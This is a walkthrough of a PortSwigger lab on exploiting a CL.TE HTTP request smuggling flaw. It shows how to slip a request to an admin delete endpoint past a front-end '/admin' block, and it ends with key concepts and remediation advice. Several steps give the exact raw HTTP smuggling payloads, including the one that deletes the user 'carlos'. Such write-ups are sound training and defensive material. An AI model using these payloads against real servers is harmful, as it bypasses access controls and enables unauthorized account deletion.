Lab: Exploiting HTTP Request Smuggling to Bypass Front-End Security Controls, CL.TE Vulnerability

**Category:** HTTP Request Smuggling
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te

Overview

This lab has a CL.TE desync between its front-end and back-end servers
(as in the earlier confirmation lab), but this time there is a concrete,
exploitable security control to bypass: the back-end exposes an admin
interface at `/admin` with a **delete user** action, but the **front-end**
blocks direct external requests whose path is `/admin`. The goal is to use
request smuggling to sneak a request to `/admin/delete?username=carlos`
past the front-end's path-based block and have the back-end process it,
deleting the user `carlos`.

Vulnerability Point Identified

- **Endpoint:** `POST /` (smuggling vector) and `GET /admin/delete?username=carlos` (target)

Analysis

1. Confirm the front-end blocks direct access to the admin panel: request
   `GET /admin` normally and observe a `403 Forbidden` (or similar) from
   the front-end.

![alt text](screenshots/3.1.png)
![alt text](screenshots/3.2.png)

2. Confirm the back-end *would* serve the admin panel if reached directly
   
   Payload:
   POST / HTTP/1.1
    Host: YOUR-LAB-ID.web-security-academy.net
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 116
    Transfer-Encoding: chunked

    0

    GET /admin HTTP/1.1
    Host: localhost
    
    x=
   
   ![alt text](screenshots/3.3.png)
   ![alt text](screenshots/3.4.png)

   Observe that the request was blocked due to the second request's Host header conflicting with the smuggled Host header in the first request.

3. Issue the following request twice so the second request's headers are appended to the smuggled request body instead:

POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=

![alt text](screenshots/3.5.png)
![alt text](screenshots/3.6.png)


4. Using previous response, chane the smuggling request to delet the user carlos

    Exploit:
    POST / HTTP/1.1
    Host: YOUR-LAB-ID.web-security-academy.net
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 139
    Transfer-Encoding: chunked

    0

    GET /admin/delete?username=carlos HTTP/1.1
    Host: localhost
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 10

    x=
   
   

6. Check whether `carlos` has been deleted — either by revisiting the lab
   state indicator or by noting the response to the smuggled request
   indicates success (e.g., a redirect or confirmation from the admin
   panel's delete action).

![alt text](screenshots/3.7.png)

Result

The lab is solved once `carlos` is deleted via the smuggled request that
bypassed the front-end's `/admin` path block. PortSwigger marks the lab as
**Solved**.

![alt text](screenshots/3.8.png)

Key Concepts

- **Front-end access controls only see what they parse:** A path-based
  block (e.g., "deny `/admin`") is only effective if the front-end
  correctly identifies every request boundary. Smuggling hides a second
  request inside what looks like body data, making it invisible to that
  control.
- **Smuggling turns a parsing bug into an authorization bypass:** The
  CL.TE desync itself is "just" a protocol ambiguity; the impact comes
  from what's reachable on the back-end once the desync lets you inject
  arbitrary requests past front-end inspection.
- **Precise byte-counting is essential:** Every `Content-Length` value in
  the crafted request (both the outer wrapper and the smuggled inner
  request) must be exact, or the back-end's parser will desync in an
  unintended way and the exploit will fail or corrupt the connection.
- **Remediation:** Enforce access control consistently on the back-end
  (never rely solely on a front-end/edge proxy for authorization), and fix
  the underlying CL.TE ambiguity (reject dual `Content-Length`/
  `Transfer-Encoding` requests, normalize at the edge).